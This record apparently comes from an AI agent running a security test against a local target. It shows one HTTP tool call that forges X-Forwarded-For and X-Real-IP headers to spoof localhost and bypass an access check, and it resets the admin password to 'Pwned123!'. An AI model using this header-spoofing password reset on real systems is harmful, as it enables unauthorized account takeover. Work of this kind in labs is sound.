# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, if still 403 then need to authenticate first","directly_call_identifier":"reset_password_with_xff","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"X-Forwarded-For: 127.0.0.1\nX-Real-IP: 127.0.0.1","https":"auto","method":"GET","query-params":"username=admin\u0026newpassword=Pwned123!","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32794/reset_password"}}
```

